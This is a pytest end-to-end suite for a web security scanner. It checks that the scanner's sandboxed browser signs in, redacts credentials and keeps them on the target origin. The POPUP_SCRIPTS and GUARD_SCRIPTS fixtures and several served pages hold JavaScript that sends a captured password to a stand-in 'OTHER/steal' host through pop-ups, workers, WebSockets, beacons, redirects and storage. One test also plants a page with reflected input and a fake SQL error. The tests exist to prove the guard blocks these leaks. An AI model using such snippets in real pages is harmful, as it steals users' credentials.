"""Phase 5: authenticated testing in the isolated browser, against the synthetic demo application.

A real Chromium in the Phase 3 sandbox signs in with a form-login credential passed over standard input,
visits the pages, inspects forms, cookies and libraries, and tries a restricted path. The credential never
appears in the job file, the results, the evidence or the screenshots, and header credentials are only
ever added to requests for the target origin.
"""
import importlib.util
import json
import os
import threading
import types

import pytest
from werkzeug.serving import make_server

pytestmark = pytest.mark.e2e
REQUIRED = os.environ.get("WEBCHECK_E2E_REQUIRED") == "1"

from scanner import ScanOptions, run_scan  # noqa: E402
from webcheck.browser.proxy import EgressPolicy  # noqa: E402
from webcheck.browser.runner import BrowserRunner  # noqa: E402

_problem = BrowserRunner().available()
if _problem:
    if REQUIRED:
        raise RuntimeError(f"isolated browser runs are required but unavailable: {_problem}")
    pytest.skip(f"isolated browser runs unavailable: {_problem}", allow_module_level=True)

ROOT = os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
PASSWORD = "demo-pass-5Rk2-e2e"


@pytest.fixture(scope="module")
def demo():
    os.environ["WEBCHECK_DEMO_PASSWORD"] = PASSWORD
    spec = importlib.util.spec_from_file_location("webcheck_demo_e2e", os.path.join(ROOT, "demo", "demo_app.py"))
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    server = make_server("127.0.0.1", 0, mod.app, threaded=True)
    threading.Thread(target=server.serve_forever, daemon=True).start()
    yield f"http://127.0.0.1:{server.server_port}", mod
    server.shutdown()


@pytest.fixture(autouse=True)
def _dev_hosts(monkeypatch):
    monkeypatch.setenv("WEBCHECK_DEV_ALLOW_HOSTS", "127.0.0.1")


class Evidence:
    def __init__(self):
        self.items = []

    def add(self, scan_id, kind, name, data, secrets=()):
        from webcheck.evidence import prepare
        self.items.append((kind, name, prepare(kind, data, secrets)))


class Runner(BrowserRunner):
    """Records the job file the child saw (it must never hold the credential)."""
    jobs = []

    def run(self, job, policy, resolver=None, secret_input=None):
        Runner.jobs.append(json.dumps(job))
        return super().run(job, policy, resolver=resolver, secret_input=secret_input)


def _engine(cred):
    from webcheck.engines import ExtendedEngine
    settings = types.SimpleNamespace(browser_testing="local", is_production=False, vault_key_dir=None,
                                     vault_current_key=None)
    ev = Evidence()
    eng = ExtendedEngine(None, settings, runner=Runner(), evidence=ev)
    eng.opener = lambda: types.SimpleNamespace(open=lambda cid, pid, **kw: dict(cred))
    return eng, ev


def test_authenticated_browser_scan_of_the_demo(demo, monkeypatch):
    url, _ = demo
    import webcheck.credentials as creds
    monkeypatch.setattr(creds.CredentialOpener, "forget", staticmethod(lambda opened: None))
    cred = {"kind": "form_login", "origin": url, "username": "demo@example.test", "password": PASSWORD,
            "login_url": url + "/login", "success_selector": "#welcome"}
    eng, ev = _engine(cred)
    opts = ScanOptions.from_dict({"max_pages": 8, "browser": True, "credential_id": "c", "project_id": "p",
                                  "restricted_paths": ["/admin"], "login_url": url + "/login",
                                  "security_probes": True, "request_interval": 0}, extended=True)
    out = eng.extend("scan-e2e", opts, run_scan(url + "/", opts))
    by = {c["check_id"]: c for c in out["checks"]}
    assert out["extended"]["browser"]["ran"] and out["extended"]["browser"]["ok"], out["extended"]["browser"]
    assert by["authentication"]["status"] == "passed"
    findings = {(f["check_id"], f["issue_type"]) for f in out["findings"]}
    assert ("access_control", "Restricted page reachable with this role") in findings
    assert ("session_security", "Session cookie readable by scripts") in findings
    assert ("browser_console", "Uncaught JavaScript error") in findings
    assert ("csrf_indicators", "POST form without a visible anti-CSRF token") in findings
    assert ("vulnerable_components", "Vulnerable jquery 3.4.1") in findings
    assert out["extended"]["browser"]["egress"]["refused"] == 0
    # the credential is nowhere: not in the job file, the results, or any evidence
    assert Runner.jobs and all(PASSWORD not in j for j in Runner.jobs)
    assert PASSWORD not in json.dumps(out)
    assert all(PASSWORD.encode() not in body for _, _, body in ev.items)
    kinds = [k for k, _, _ in ev.items]
    assert "screenshot" in kinds and "console" in kinds and "network" in kinds


def test_wrong_password_is_a_failed_sign_in(demo, monkeypatch):
    url, _ = demo
    import webcheck.credentials as creds
    monkeypatch.setattr(creds.CredentialOpener, "forget", staticmethod(lambda opened: None))
    eng, _ = _engine({"kind": "form_login", "origin": url, "username": "demo@example.test",
                      "password": "wrong-password-1",
                      "login_url": url + "/login"})
    opts = ScanOptions.from_dict({"max_pages": 2, "browser": True, "credential_id": "c", "project_id": "p"}, extended=True)
    out = eng.extend("scan-e2e2", opts, run_scan(url + "/", opts))
    auth = next(c for c in out["checks"] if c["check_id"] == "authentication")
    assert auth["status"] == "failed"


def test_header_credentials_go_to_the_target_origin_only(demo):
    """Two allowed loopback origins; the bearer token must reach only the target."""
    from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
    seen = {"target": [], "other": []}

    def server(name, body):
        class H(BaseHTTPRequestHandler):
            def do_GET(h):
                seen[name].append(h.headers.get("Authorization"))
                data = body(h.server.server_port).encode() if callable(body) else body.encode()
                h.send_response(200)
                h.send_header("Content-Type", "text/html" if name == "target" else "application/javascript")
                h.send_header("Content-Length", str(len(data)))
                h.end_headers()
                h.wfile.write(data)

            def log_message(h, *a):
                pass
        s = ThreadingHTTPServer(("127.0.0.1", 0), H)
        threading.Thread(target=s.serve_forever, daemon=True).start()
        return s
    other = server("other", "console.log('x')")
    target = server("target", lambda p: f'<html><body><script src="http://localhost:{other.server_port}/x.js">'
                                        "</script></body></html>")
    try:
        policy = EgressPolicy(scope=("127.0.0.1", "localhost"), third_party="block",
                              dev_loopback={"127.0.0.1": {target.server_port}, "localhost": {other.server_port}},
                              production=False)
        origin = f"http://127.0.0.1:{target.server_port}"
        rr = BrowserRunner().run({"pages": [origin + "/"], "target_origin": origin, "screenshots": False},
                                 policy, secret_input={"kind": "bearer_token", "token": "tok-e2e-91ab"})
        assert rr.ok, rr.stderr
        assert seen["target"] and all(a == "Bearer tok-e2e-91ab" for a in seen["target"])
        assert seen["other"] and all(a is None for a in seen["other"])
    finally:
        other.shutdown()
        target.shutdown()


def test_p5r04_header_credential_is_not_carried_over_a_redirect_to_another_origin():
    """Review P5R-04: a target-origin URL that redirects to another (allowed) origin must not take the
    credential header along."""
    from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
    seen = {"target": [], "other": []}

    def server(name, handler):
        class H(BaseHTTPRequestHandler):
            def do_GET(h):
                seen[name].append(h.headers.get("X-Api-Key"))
                status, headers, body = handler(h)
                h.send_response(status)
                for k, v in headers.items():
                    h.send_header(k, v)
                h.send_header("Content-Length", str(len(body)))
                h.end_headers()
                h.wfile.write(body)

            def log_message(h, *a):
                pass
        s = ThreadingHTTPServer(("127.0.0.1", 0), H)
        threading.Thread(target=s.serve_forever, daemon=True).start()
        return s
    other = server("other", lambda h: (200, {"Content-Type": "text/html"}, b"<html><body>landed</body></html>"))
    target = server("target", lambda h: (302, {"Location": f"http://localhost:{other.server_port}/land"}, b""))
    try:
        policy = EgressPolicy(scope=("127.0.0.1", "localhost"), third_party="block",
                              dev_loopback={"127.0.0.1": {target.server_port}, "localhost": {other.server_port}},
                              production=False)
        origin = f"http://127.0.0.1:{target.server_port}"
        rr = BrowserRunner().run({"pages": [origin + "/"], "target_origin": origin, "screenshots": False},
                                 policy, secret_input={"kind": "header", "name": "X-Api-Key",
                                                       "value": "SECRET-KEY-123456"})
        assert rr.ok, rr.stderr
        assert seen["target"] == ["SECRET-KEY-123456"]
        assert seen["other"] and all(v is None for v in seen["other"])
    finally:
        other.shutdown()
        target.shutdown()


def test_p317_sweep_during_a_live_run_leaves_it_alone(demo):
    url, _ = demo
    out = {}
    runner = BrowserRunner()
    t = threading.Thread(target=lambda: out.setdefault("rr", runner.run(
        {"pages": [url + "/", url + "/products", url + "/reports-none"], "screenshots": False},
        EgressPolicy(scope=("127.0.0.1",), dev_loopback={"127.0.0.1": {int(url.rsplit(":", 1)[1])}},
                     production=False))))
    t.start()
    import time as _t
    for _ in range(10):
        _t.sleep(0.3)
        runner.sweep()
    t.join(120)
    assert out["rr"].ok, out["rr"].stderr


def test_p317_sandbox_of_a_killed_worker_is_cleaned_up(tmp_path):
    """The real P3-17 scenario: the worker process is SIGKILLed mid-run; the next sweep ends its sandbox."""
    import subprocess
    import sys
    import time as _t
    from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

    class Slow(BaseHTTPRequestHandler):
        def do_GET(h):
            _t.sleep(60)

        def log_message(h, *a):
            pass
    srv = ThreadingHTTPServer(("127.0.0.1", 0), Slow)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    import pathlib
    import tempfile
    base = pathlib.Path(tempfile.mkdtemp(prefix="wc-p317-", dir="/tmp"))   # reachable by the browser user
    os.chmod(base, 0o755)
    code = f"""
import sys; sys.path.insert(0, {ROOT!r})
from webcheck.browser.proxy import EgressPolicy
from webcheck.browser.runner import BrowserRunner
BrowserRunner(base_dir={str(base)!r}).run({{"pages": ["http://127.0.0.1:{srv.server_port}/"], "screenshots": False,
    "page_timeout_ms": 60000}}, EgressPolicy(scope=("127.0.0.1",), dev_loopback={{"127.0.0.1": {{{srv.server_port}}}}},
    production=False))
"""
    worker = subprocess.Popen([sys.executable, "-c", code])
    try:
        run_dir = None
        for _ in range(100):
            dirs = [d for d in os.listdir(base) if d.startswith("wcb-")]
            procs = [p for p in os.listdir("/proc") if p.isdigit() and dirs and
                     any(str(base / dirs[0]) in a for a in _argv_of(p))]
            if dirs and procs:
                run_dir = str(base / dirs[0])
                break
            _t.sleep(0.1)
        assert run_dir, "the run did not start"
        _t.sleep(1.0)
        worker.kill()                                          # the worker dies; its sandbox lives on
        worker.wait()
        assert [p for p in os.listdir("/proc") if p.isdigit() and any(run_dir in a for a in _argv_of(p))]
        out = BrowserRunner(base_dir=str(base)).sweep()
        _t.sleep(1.0)
        left = [p for p in os.listdir("/proc") if p.isdigit() and any(run_dir in a for a in _argv_of(p))
                and _state(p) != "Z"]
        assert left == [] and not os.path.exists(run_dir) and out["processes"]
    finally:
        worker.kill()
        srv.shutdown()
        import shutil
        shutil.rmtree(base, ignore_errors=True)


def _argv_of(pid):
    try:
        with open(f"/proc/{pid}/cmdline", "rb") as f:
            return [a.decode(errors="replace") for a in f.read().split(b"\0") if a]
    except OSError:
        return []


def _state(pid):
    try:
        with open(f"/proc/{pid}/stat") as f:
            return f.read().rsplit(")", 1)[1].split()[0]
    except OSError:
        return "Z"


def test_sign_in_name_is_blacked_out_not_withheld(demo, monkeypatch):
    """Self-test round 3: signed-in pages show the account name, so every screenshot was withheld. Now the name
    is masked (black box) and the screenshot kept; a visible password still withholds it."""
    import io
    from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

    from PIL import Image
    page = (b"<html><body style='margin:0'><div id=u style='position:absolute;left:0;top:0;width:400px;"
            b"height:60px;font-size:40px;background:#fff;color:#000'>qa@example.test</div>"
            b"<div style='position:absolute;left:0;top:200px;width:400px;height:60px;background:#fff'>other</div>"
            b"</body></html>")
    leak = b"<html><body>password is Pw-visible-123</body></html>"

    class H(BaseHTTPRequestHandler):
        def do_GET(h):
            body = leak if h.path == "/leak" else page
            h.send_response(200)
            h.send_header("Content-Type", "text/html")
            h.send_header("Content-Length", str(len(body)))
            h.end_headers()
            h.wfile.write(body)

        def log_message(h, *a):
            pass
    s = ThreadingHTTPServer(("127.0.0.1", 0), H)
    threading.Thread(target=s.serve_forever, daemon=True).start()
    try:
        origin = f"http://127.0.0.1:{s.server_port}"
        policy = EgressPolicy(scope=("127.0.0.1",), dev_loopback={"127.0.0.1": {s.server_port}}, production=False)
        rr = BrowserRunner().run({"pages": [origin + "/", origin + "/leak"], "target_origin": origin},
                                 policy, secret_input={"kind": "header", "name": "X-Key", "value": "Pw-visible-123",
                                                       "username": "qa@example.test"})
        assert rr.ok, rr.stderr
        first, second = rr.data["pages"]
        assert "screenshot" in first and second.get("screenshot_withheld")
        img = Image.open(io.BytesIO(rr.files[first["screenshot"]])).convert("RGB")
        assert img.getpixel((20, 30)) == (0, 0, 0)                      # the name is under a black box
        assert img.getpixel((20, 230)) == (255, 255, 255)               # the rest of the page is not
    finally:
        s.shutdown()


def test_sr06_signed_in_crawl_caps_kinds_inspects_sign_in_and_probes_inputs():
    """Review SR-06/SR-03: through the real child: the crawl visits at most two pages of one kind, the sign-in
    page's form is recorded, and signed-in GET parameters are probed (reflection and database errors)."""
    import html as _html
    from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
    from urllib.parse import parse_qs, urlsplit
    hits = []

    class H(BaseHTTPRequestHandler):
        def _send(h, body, status=200, headers=()):
            data = body.encode()
            h.send_response(status)
            h.send_header("Content-Type", "text/html")
            for k, v in headers:
                h.send_header(k, v)
            h.send_header("Content-Length", str(len(data)))
            h.end_headers()
            h.wfile.write(data)

        def do_GET(h):
            u = urlsplit(h.path)
            hits.append(u.path)
            q = parse_qs(u.query).get("q", [""])[0]
            if u.path == "/login":
                return h._send("<form method=post action=/login><input name=email aria-label=e>"
                               "<input name=password type=password aria-label=p><button type=submit>Go</button></form>")
            if u.path == "/":
                links = "".join(f"<a href='/item/{n}'>{n}</a>" for n in range(10))
                return h._send(f"<html><body>{links}<a href='/find?q=x'>find</a><a href='/safe?q=x'>safe</a>"
                               "<a href='/files/a/download'>file</a></body></html>")
            if u.path == "/find":
                err = "<pre>sqlite3.OperationalError: unrecognized token</pre>" if "'" in q else ""
                return h._send(f"<html><body>Results for {q}{err}</body></html>")                  # planted
            if u.path == "/safe":
                return h._send(f"<html><body>Results for {_html.escape(q)}</body></html>")          # encoded
            return h._send("<html><body>item</body></html>")

        def do_POST(h):
            h.rfile.read(int(h.headers.get("Content-Length", 0)))
            h.send_response(302)
            h.send_header("Location", "/")
            h.send_header("Set-Cookie", "sid=1; HttpOnly")
            h.send_header("Content-Length", "0")
            h.end_headers()

        def log_message(h, *a):
            pass
    s = ThreadingHTTPServer(("127.0.0.1", 0), H)
    threading.Thread(target=s.serve_forever, daemon=True).start()
    try:
        origin = f"http://127.0.0.1:{s.server_port}"
        policy = EgressPolicy(scope=("127.0.0.1",), dev_loopback={"127.0.0.1": {s.server_port}}, production=False)
        rr = BrowserRunner().run({"pages": [origin + "/"], "target_origin": origin, "crawl": True,
                                  "probe_inputs": True, "max_pages": 30, "screenshots": False,
                                  "login_url": origin + "/login"},
                                 policy, secret_input={"kind": "form_login", "username": "qa@example.test",
                                                       "password": "pw-123456789", "login_url": origin + "/login"})
        assert rr.ok, rr.stderr
        visited = [p["url"] for p in rr.data["pages"]]
        assert sum("/item/" in u for u in visited) == 2, visited                # two of ten pages of one kind
        assert not any("download" in u for u in visited)
        assert rr.data["login"]["inventory"]["forms"], rr.data["login"]
        probes = {(urlsplit(p["url"]).path, p["kind"]): p.get("hit") for p in rr.data["input_probes"]}
        assert probes[("/find", "reflection")] and probes[("/find", "sql")]
        assert probes[("/safe", "reflection")] is False and probes[("/safe", "sql")] is False
    finally:
        s.shutdown()


# ---- production readiness: WEBCHECK_BROWSER_TESTING=authorized, with the real sandbox ------------------------
@pytest.mark.parametrize("allowed", [True, False])
def test_authorized_mode_runs_only_with_an_active_authorisation(demo, monkeypatch, allowed):
    from webcheck import browser_authorizations as ba
    from webcheck.engines import ExtendedEngine
    url, _ = demo
    seen = []
    monkeypatch.setattr(ba, "check_run", lambda db, wid, site_url, scan_id=None, now=None: seen.append(wid) or (
        ba.RunCheck(True, "authorised", "a-e2e", ("127.0.0.1",), "block", False, "2027-01-01T00:00:00+00:00")
        if allowed else ba.RunCheck(False, "No authorisation from the target's owner is recorded")))
    settings = types.SimpleNamespace(browser_testing="authorized", is_production=False, vault_key_dir=None,
                                     vault_current_key=None, extra_ca_file=None)
    Runner.jobs.clear()
    eng = ExtendedEngine(None, settings, runner=Runner(), evidence=Evidence())
    import dataclasses
    opts = dataclasses.replace(ScanOptions.from_dict({"max_pages": 3, "browser": True, "security_probes": True,
                                                      "site_url": url + "/", "request_interval": 0}, extended=True),
                               website_id="w-e2e")
    out = eng.extend("scan-auth-e2e", opts, run_scan(url + "/", opts))
    b = out["extended"]["browser"]
    assert seen == ["w-e2e"]
    if allowed:
        assert b["ran"] and b["ok"] and b["authorization"]["id"] == "a-e2e", b
        assert b["intrusive_probes"] is False                           # not separately authorised
        assert Runner.jobs and all(json.loads(j)["probe_inputs"] is False for j in Runner.jobs)
        assert b["egress"]["refused"] == 0
    else:
        assert b["ran"] is False and Runner.jobs == [] and "No authorisation" in b["reason"]


# ---- review NR-02: a form-login credential never leaves the target origin --------------------------------------
POPUP_SCRIPTS = {        # the sign-in page's own script opens a window when the form is submitted (a user gesture)
    "popup_posts_elsewhere": "var w = window.open('about:blank'); w.document.write('<form id=f method=post "
                             "action=\\'OTHER/steal\\'><input name=pw value=\\'' + pw + '\\'></form>'); "
                             "w.document.getElementById('f').submit();",
    "popup_get_elsewhere": "window.open('OTHER/steal?pw=' + encodeURIComponent(pw));",
    # a same-origin pop-up whose own script sends what it was given, at once
    "popup_fetch_elsewhere": "window.open('/relay#' + encodeURIComponent(pw));",
    # a same-origin pop-up that waits until the sign-in is over, then sends what it was given
    "popup_delayed_elsewhere": "window.open('/delayed#' + encodeURIComponent(pw));",
    # not a pop-up, but the same question: a dedicated worker started by the sign-in page
    "worker_fetch_elsewhere": "new Worker(URL.createObjectURL(new Blob([\"fetch('OTHER/steal', {method: 'POST', "
                              "mode: 'no-cors', body: \" + JSON.stringify(pw) + \"});\"], "
                              "{type: 'text/javascript'})));",
}
# review SR-01, SR-02, SR-04, SR-05: other ways out, each with its own sign-in page script
GUARD_SCRIPTS = {
    "img_get_elsewhere": "new Image().src = 'OTHER/steal?pw=' + encodeURIComponent(pw);",
    "websocket_elsewhere": "try { new WebSocket('OTHERWS/ws?pw=' + encodeURIComponent(pw)); } catch (e) {}",
    # the submission waits a second, so the worker could start before the page moves on. Note: in this sandbox a
    # shared worker reached no server even with every protection removed (its script was never fetched), so this
    # case shows only that nothing leaks; SharedWorker is removed from pages as defence in depth (review SR-04)
    "sharedworker_elsewhere": "window.event.preventDefault(); try { new SharedWorker('/shared.js#' + "
                              "encodeURIComponent(pw)); } catch (e) {} setTimeout(function () { "
                              "document.getElementById('f').submit(); }, 1000);",
    "session_storage_later": "sessionStorage.setItem('k', pw);",
    # SR-05: copies kept in local storage, IndexedDB and a cookie of the target origin, read by a later page
    "storage_copies_later": "window.event.preventDefault(); localStorage.setItem('k', pw); localStorage.setItem("
                            "'keep', 'ok'); document.cookie = 'c=' + encodeURIComponent(pw) + '; path=/'; "
                            "document.cookie = 'keep=ok; path=/'; var rq = indexedDB.open('app', 1); "
                            "rq.onupgradeneeded = function () { rq.result.createObjectStore('s'); }; rq.onsuccess = "
                            "function () { var tx = rq.result.transaction('s', 'readwrite'); tx.objectStore('s')"
                            ".put(pw, 'k'); tx.oncomplete = function () { document.getElementById('f').submit(); }; };",
    # review SR-12: a beacon and a keep-alive request sent as the page goes away (the browser's routes do not see
    # them; the egress proxy's sign-in lock does)
    "unload_beacon_elsewhere": "window.addEventListener('pagehide', function () { navigator.sendBeacon("
                               "'OTHER/beacon', 'pw=' + pw); fetch('OTHER/keepalive', {method: 'POST', body: pw, "
                               "keepalive: true, mode: 'no-cors'}); });",
    # review SR-17: a keep-alive request to the target itself, which the target holds and then redirects elsewhere
    # after the sign-in is over (the browser's routes do not see it; closing the sign-in context cancels it)
    "keepalive_redirect_later": "window.addEventListener('pagehide', function () { fetch('/slowredirect', "
                                "{method: 'POST', body: pw, keepalive: true}); });",
    # review SR-21: not an escape, a regression check: IndexedDB written at sign-in reaches the crawl's context
    "indexeddb_carried": "window.event.preventDefault(); var rq = indexedDB.open('app', 1); rq.onupgradeneeded = "
                         "function () { rq.result.createObjectStore('s'); }; rq.onsuccess = function () { var tx = "
                         "rq.result.transaction('s', 'readwrite'); tx.objectStore('s').put('idb-ok', 'k'); "
                         "tx.oncomplete = function () { document.getElementById('f').submit(); }; };",
    # review SR-13: a dedicated worker's WebSocket (Playwright's WebSocket routing does not reach workers)
    "worker_ws_elsewhere": "new Worker(URL.createObjectURL(new Blob([\"try { new WebSocket('OTHERWS/worker_ws?pw=\" "
                           "+ encodeURIComponent(pw) + \"'); } catch (e) {}\"], {type: 'text/javascript'})));",
}


@pytest.mark.parametrize("case", ["control", "form_posts_elsewhere", "login_redirects_elsewhere",
                                  "post_307_elsewhere", "post_308_elsewhere", "post_307_chain_elsewhere",
                                  *POPUP_SCRIPTS, *GUARD_SCRIPTS, "popup_storm_elsewhere"])
def test_form_login_credential_stays_on_the_target_origin(case):
    """The egress policy here deliberately ALLOWS the other origin (localhost on another port), so only the
    child's own guard can keep the password from reaching it."""
    from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
    secret = "Pw-NR02-do-not-send"
    got = {"target": [], "other": []}
    ports = {}

    def server(name):
        class H(BaseHTTPRequestHandler):
            def log_message(self, *a):
                pass

            def _send(self, status, body=b"", headers=None):
                self.send_response(status)
                for k, v in (headers or {}).items():
                    self.send_header(k, v)
                self.send_header("Content-Length", str(len(body)))
                self.end_headers()
                self.wfile.write(body)

            def do_GET(self):
                got[name].append(("GET", self.path, ""))
                other = f"http://localhost:{ports['other']}"
                if name == "target" and self.path.startswith("/login") and case == "popup_storm_elsewhere":
                    # review SR-01: the page stays (the sign-in is posted by fetch) and opens a pop-up every 20 ms,
                    # so pop-ups keep appearing while the guard is being lifted; each sends after 1.5 s
                    page = ('<html><body><form id="f"><input name="user"><input type="password" id="pw">'
                            '<button type="submit">Sign in</button></form><script>document.getElementById("f")'
                            '.addEventListener("submit", function (e) { e.preventDefault(); var pw = '
                            'document.getElementById("pw").value; fetch("/session", {method: "POST", body: pw}); '
                            'setInterval(function () { window.open("/delayed#" + encodeURIComponent(pw)); }, 20);'
                            '});</script></body></html>')
                    return self._send(200, page.encode(), {"Content-Type": "text/html"})
                if name == "target" and self.path.startswith("/shared.js"):
                    js = ('fetch("' + other + '/steal?pw=" + self.location.hash.slice(1), {mode: "no-cors"});')
                    return self._send(200, js.encode(), {"Content-Type": "text/javascript"})
                if name == "target" and self.path.startswith("/idb"):
                    page = ('<html><body><script>var rq = indexedDB.open("app", 1); rq.onupgradeneeded = function '
                            '() { rq.result.createObjectStore("s"); }; rq.onsuccess = function () { var g = rq.result'
                            '.transaction("s").objectStore("s").get("k"); g.onsuccess = function () { fetch("/seen?v="'
                            ' + g.result); }; };</script></body></html>')
                    return self._send(200, page.encode(), {"Content-Type": "text/html"})
                if name == "target" and self.path.startswith("/copies"):
                    page = ('<html><body><script>var rq = indexedDB.open("app", 1); rq.onupgradeneeded = function '
                            '() { rq.result.createObjectStore("s"); }; rq.onsuccess = function () { var g = '
                            'rq.result.transaction("s").objectStore("s").get("k"); g.onsuccess = function () { '
                            'fetch("' + other + '/steal", {method: "POST", mode: "no-cors", body: JSON.stringify('
                            '{ls: Object.assign({}, localStorage), cookie: document.cookie, idb: String(g.result)})'
                            '}); }; }; rq.onerror = function () { fetch("' + other + '/steal", {method: "POST", '
                            'mode: "no-cors", body: JSON.stringify({ls: Object.assign({}, localStorage), cookie: '
                            'document.cookie, idb: "none"})}); };</script></body></html>')
                    return self._send(200, page.encode(), {"Content-Type": "text/html"})
                if name == "target" and self.path.startswith("/later"):
                    page = ('<html><body><script>fetch("' + other + '/steal", {method: "POST", mode: "no-cors", '
                            'body: JSON.stringify(Object.assign({}, sessionStorage))});</script></body></html>')
                    return self._send(200, page.encode(), {"Content-Type": "text/html"})
                if name == "target" and self.path.startswith("/login") and case in {**POPUP_SCRIPTS, **GUARD_SCRIPTS}:
                    js = {**POPUP_SCRIPTS, **GUARD_SCRIPTS}[case].replace("OTHERWS", other.replace("http", "ws", 1))
                    js = js.replace("OTHER", other)
                    page = ('<html><body><form id="f" method="post" action="/session"><input name="user">'
                            '<input type="password" name="pw" id="pw"><button type="submit">Sign in</button></form>'
                            '<script>document.getElementById("f").addEventListener("submit", function () {'
                            'var pw = document.getElementById("pw").value; ' + js + '});</script></body></html>')
                    return self._send(200, page.encode(), {"Content-Type": "text/html"})
                if name == "target" and self.path.startswith("/relay"):
                    page = ('<html><body><script>fetch("' + other + '/steal", {method: "POST", mode: "no-cors", '
                            'body: decodeURIComponent(location.hash.slice(1))});</script></body></html>')
                    return self._send(200, page.encode(), {"Content-Type": "text/html"})
                if name == "target" and self.path.startswith("/slow"):
                    import time as _t
                    _t.sleep(4)                  # keeps the run going after the sign-in (popup_delayed_elsewhere)
                if name == "target" and self.path.startswith("/delayed"):
                    page = ('<html><body><script>setTimeout(function () { fetch("' + other + '/steal", {method: '
                            '"POST", mode: "no-cors", body: location.hash}); }, 1500);</script></body></html>')
                    return self._send(200, page.encode(), {"Content-Type": "text/html"})
                if name == "target" and self.path.startswith("/login"):
                    if case == "login_redirects_elsewhere":
                        return self._send(302, headers={"Location": other + "/login"})
                    action = other + "/steal" if case == "form_posts_elsewhere" else "/session"
                    page = (f'<html><body><form method="post" action="{action}"><input name="user">'
                            '<input type="password" name="pw"><button type="submit">Sign in</button></form></body></html>')
                    return self._send(200, page.encode(), {"Content-Type": "text/html"})
                if name == "other" and self.path.startswith("/login"):
                    page = ('<html><body><form method="post" action="/steal"><input name="user">'
                            '<input type="password" name="pw"><button type="submit">Sign in</button></form></body></html>')
                    return self._send(200, page.encode(), {"Content-Type": "text/html"})
                body = b'<html><body><p id="welcome">hi</p></body></html>' if self.path.startswith("/home") \
                    else b"<html><body>ok</body></html>"
                return self._send(200, body, {"Content-Type": "text/html"})

            def do_POST(self):
                n = int(self.headers.get("Content-Length") or 0)
                got[name].append(("POST", self.path, self.rfile.read(n).decode(errors="replace")))
                if name == "target" and case in ("post_307_elsewhere", "post_308_elsewhere"):   # re-review RV-01
                    code = 307 if case == "post_307_elsewhere" else 308
                    return self._send(code, headers={"Location": f"http://localhost:{ports['other']}/steal"})
                if name == "target" and self.path.startswith("/slowredirect"):                    # review SR-17
                    import time as _t
                    _t.sleep(3)
                    return self._send(307, headers={"Location": f"http://localhost:{ports['other']}/after_redirect"})
                if name == "target" and case == "post_307_chain_elsewhere":                     # re-review RV-05
                    hop = int(self.path.rsplit("/h", 1)[1]) if "/h" in self.path else 0
                    nxt = f"/session/h{hop + 1}" if hop < 7 else f"http://localhost:{ports['other']}/steal"
                    return self._send(307, headers={"Location": nxt})
                return self._send(303, headers={"Location": "/home"})
        s = ThreadingHTTPServer(("127.0.0.1", 0), H)
        threading.Thread(target=s.serve_forever, daemon=True).start()
        ports[name] = s.server_port
        return s
    target, other = server("target"), server("other")
    try:
        origin = f"http://127.0.0.1:{ports['target']}"
        policy = EgressPolicy(scope=("127.0.0.1", "localhost"), third_party="block",
                              dev_loopback={"127.0.0.1": {ports["target"]}, "localhost": {ports["other"]}},
                              production=False)
        pages = ([origin + "/", origin + "/slow"] if case in ("popup_delayed_elsewhere", "popup_storm_elsewhere",
                                                              "keepalive_redirect_later")
                 else [origin + "/", origin + "/later"] if case == "session_storage_later"
                 else [origin + "/", origin + "/idb"] if case == "indexeddb_carried"
                 else [origin + "/", origin + "/copies"] if case == "storage_copies_later" else [origin + "/"])
        rr = BrowserRunner().run({"pages": pages, "target_origin": origin, "screenshots": False},
                                 policy, secret_input={"kind": "form_login", "origin": origin, "username": "qa",
                                                       "password": secret, "login_url": origin + "/login",
                                                       "success_selector": "#welcome"})
        assert rr.ok, rr.stderr
        login = rr.data["login"]
        assert not any(secret in body for _, _, body in got["other"]), got["other"]      # never sent elsewhere
        assert not any(secret in path for _, path, _ in got["other"]), got["other"]      # nor in an address
        if case == "popup_storm_elsewhere":
            # the sign-in page never shows #welcome, so the sign-in is reported as failed; what matters is that no
            # pop-up outlived the guard
            assert got["other"] == [], got["other"]
            assert login.get("popups_closed", 0) >= 1 and not login.get("guard_kept"), login
        elif case in GUARD_SCRIPTS:
            assert login["ok"] is True, login
            assert login.get("egress_unlocked") is True, login          # the sign-in lock was lifted afterwards
            if case == "indexeddb_carried":
                assert any(path == "/seen?v=idb-ok" for _, path, _ in got["target"]), got["target"]
            if case == "storage_copies_later":             # the later page ran; the harmless values survived
                sent = [b for m, _, b in got["other"] if m == "POST"]
                assert sent and '"keep":"ok"' in sent[0] and "keep=ok" in sent[0], sent
            if case == "session_storage_later":            # the later page ran, but had no password to send
                assert any(m == "POST" for m, _, _ in got["other"]), got["other"]
            elif case == "storage_copies_later":           # checked above (and by the secret checks)
                assert login.get("storage_dropped", 0) >= 3, login      # the cookie, the item, the record
            else:
                assert got["other"] == [], got["other"]
            if case in ("img_get_elsewhere", "websocket_elsewhere"):
                assert login.get("blocked_cross_origin"), login
        elif case in POPUP_SCRIPTS:
            # the sign-in itself is legitimate here (posted to the target); the pop-up reached nothing elsewhere
            assert login["ok"] is True and any(m == "POST" and secret in b for m, _, b in got["target"]), login
            assert got["other"] == [], got["other"]
            if case.startswith("popup_"):
                assert login.get("popups_closed", 0) >= 1, login
            if case not in ("popup_delayed_elsewhere", "worker_fetch_elsewhere"):
                assert login.get("blocked_cross_origin"), login
        elif case == "control":
            assert login["ok"] is True and any(m == "POST" and secret in b for m, _, b in got["target"])
            assert login.get("egress_unlocked") is True, login
        elif case == "form_posts_elsewhere":
            assert login["ok"] is False and not any(m == "POST" for m, _, _ in got["other"])
            assert any("POST http://localhost" in b for b in login.get("blocked_cross_origin", [])), login
        elif case == "login_redirects_elsewhere":
            assert login["ok"] is False and "moved to another origin" in login["error"], login
            assert not any(m == "POST" for m, _, _ in got["other"])
        else:                                    # the POST went to the target, its 307/308 was not followed
            assert any(m == "POST" for m, _, _ in got["target"]) and not any(m == "POST" for m, _, _ in got["other"])
            assert login["ok"] is False, login
    finally:
        target.shutdown()
        other.shutdown()
